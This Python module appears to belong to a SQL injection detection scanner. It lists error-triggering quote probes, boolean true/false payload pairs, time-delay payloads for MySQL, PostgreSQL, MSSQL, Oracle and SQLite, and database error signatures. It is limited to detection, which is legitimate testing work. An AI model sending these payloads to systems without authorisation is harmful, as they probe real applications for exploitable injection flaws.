"""Detection payloads and database error fingerprints.

These are deliberately small, generic probes used to *detect* an injection
signal.  There are no data-extraction, file-read, shell or privilege payloads
in this project.
"""

from __future__ import annotations

import math

# A single quote is the smallest useful syntax probe.  The other entries cover
# common quoting contexts without trying to guess a schema.
ERROR_PAYLOADS = (
    "'",
    '"',
    "')",
    '")',
    "'-- -",
    '"-- -',
    "\\",
)

# Each tuple is (true_payload, false_payload, label).  A vulnerable target
# should return the same page for the true payload as for the original request,
# and a different page (or status) for the false payload.
BOOLEAN_PAIRS = (
    ("1 AND 1=1", "1 AND 1=2", "numeric-eq"),
    ("1 AND 2=2", "1 AND 2=3", "numeric-eq-2"),
    ("' AND '1'='1", "' AND '1'='2", "quoted-eq"),
    ("' AND '2'='2", "' AND '2'='3", "quoted-eq-2"),
    ("') AND ('1'='1", "') AND ('1'='2", "quoted-paren"),
    ('" AND "1"="1', '" AND "1"="2', "double-eq"),
)

# Templates are formatted with the number of seconds.  The same probe is tried
# twice; a single slow response is not enough.
TIME_PAYLOADS = (
    ("generic", "1 AND SLEEP({seconds})"),
    ("generic", "' AND SLEEP({seconds})-- -"),
    ("mysql", "' AND SLEEP({seconds})#"),
    ("postgres", "1 AND pg_sleep({seconds})"),
    ("postgres", "'; SELECT pg_sleep({seconds})-- -"),
    ("mssql", "1; WAITFOR DELAY '0:0:{wait}'-- -"),
    ("oracle", "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('x',{seconds})-- -"),
    ("sqlite", "1 AND sleep({seconds})"),
)

# Lower-case fragments that are specific enough to be useful.  The scanner
# only reports a match when the same fragment is absent from the baseline.
ERROR_SIGNATURES = {
    "sqlite": (
        "sqlite3.operationalerror",
        "operationalerror",
        "sqlite3.databaseerror",
        "sql logic error",
        "unrecognized token",
        "no such column",
        "no such table",
        'near "',
    ),
    "mysql": (
        "you have an error in your sql syntax",
        "warning: mysql",
        "mysqlsyntaxerrorexception",
        "check the manual that corresponds to your mysql",
    ),
    "postgresql": (
        "pg_query",
        "pg::syntaxerror",
        "syntax error at or near",
        "unterminated quoted string",
    ),
    "mssql": (
        "unclosed quotation mark",
        "incorrect syntax near",
        "microsoft ole db provider for sql server",
        "sqlexception",
    ),
    "oracle": (
        "ora-",
        "oracle error",
        "quoted string not properly terminated",
    ),
}


def build_time_payloads(seconds: float) -> tuple[tuple[str, str], ...]:
    """Return time probes with the requested delay rendered into them."""
    seconds = max(0.1, float(seconds))
    shown = f"{seconds:g}"
    wait = str(max(1, int(math.ceil(seconds))))
    return tuple(
        (dbms, template.format(seconds=shown, wait=wait))
        for dbms, template in TIME_PAYLOADS
    )
